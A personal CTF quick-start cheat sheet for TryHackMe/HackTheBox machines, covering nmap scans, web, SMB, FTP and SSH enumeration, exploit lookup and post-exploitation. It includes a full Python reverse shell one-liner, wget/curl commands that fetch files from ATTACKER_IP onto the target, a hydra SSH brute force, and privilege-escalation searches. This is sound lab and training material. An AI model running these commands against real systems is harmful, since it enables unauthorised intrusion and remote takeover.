# 🏁 CTF Quick Start Methodology

> My personal first-steps checklist when connecting to a new CTF machine (TryHackMe / HackTheBox).

---

## 1. Set Up Your Environment

```bash
# Create a working directory
mkdir -p ~/ctf/machinename/{nmap,web,exploit,loot}
cd ~/ctf/machinename
export IP=10.10.x.x   # Set target IP as variable — saves time
```

---

## 2. Initial Nmap Scan

```bash
# Fast scan first (top 1000 ports)
nmap -sV -sC -oN nmap/initial $IP

# Full port scan in background
nmap -p- --min-rate 5000 -oN nmap/allports $IP &

# UDP scan (don't skip this — SNMP, DNS often overlooked)
nmap -sU --top-ports 20 -oN nmap/udp $IP
```

**What to note:** open ports, service versions, OS hints, any unusual ports.

---

## 3. Web Enumeration (if port 80/443/8080 open)

```bash
# Directory brute force
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -o web/gobuster.txt
# or
ffuf -u http://$IP/FUZZ -w /usr/share/wordlists/dirb/common.txt

# Check robots.txt and sitemap.xml manually
curl http://$IP/robots.txt
curl http://$IP/sitemap.xml

# Subdomain enumeration
ffuf -u http://FUZZ.$DOMAIN -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

# Nikto for quick vulns
nikto -h http://$IP -o web/nikto.txt
```

---

## 4. SMB Enumeration (if port 445 open)

```bash
# List shares (no creds)
smbclient -L //$IP -N
enum4linux -a $IP

# Connect to share
smbclient //$IP/sharename -N

# Check for null session
rpcclient -U "" -N $IP
```

---

## 5. FTP (port 21)

```bash
# Check anonymous login
ftp $IP
# Username: anonymous  Password: (empty or anonymous@)

# Download everything
wget -m ftp://anonymous:anonymous@$IP
```

---

## 6. SSH (port 22)

```bash
# Check supported auth methods
ssh -v user@$IP 2>&1 | grep "Authentications"

# Brute force (only if allowed by CTF rules)
hydra -l user -P /usr/share/wordlists/rockyou.txt $IP ssh
```

---

## 7. Common Vuln Checks

```bash
# Check for known exploits by service version
searchsploit "Apache 2.4.49"
searchsploit --www "vsftpd 2.3.4"

# Metasploit search
msf> search type:exploit name:vsftpd
```

---

## 8. Useful One-Liners

```bash
# Reverse shell (Python3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("LHOST",LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Stabilise shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then: Ctrl+Z → stty raw -echo; fg → export TERM=xterm

# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Find writable directories
find / -writable -type d 2>/dev/null | grep -v proc

# Check sudo permissions
sudo -l
```

---

## 9. Transfer Files to/from Target

```bash
# Python HTTP server (attacker)
python3 -m http.server 8080

# Download on target
wget http://ATTACKER_IP:8080/file.sh -O /tmp/file.sh
curl http://ATTACKER_IP:8080/file.sh -o /tmp/file.sh

# SCP (if SSH available)
scp file.txt user@$IP:/tmp/
```

---

## 10. Flag Locations

```bash
# Common flag locations
cat /home/*/user.txt
cat /root/root.txt
find / -name "*.txt" -readable 2>/dev/null | grep -v proc
```

---

## 🔗 Resources

- [GTFOBins](https://gtfobins.github.io/) — SUID / sudo abuse
- [HackTricks](https://book.hacktricks.xyz/) — Comprehensive methodology
- [RevShells](https://www.revshells.com/) — Reverse shell generator
- [CyberChef](https://gchq.github.io/CyberChef/) — Encoding/decoding/crypto
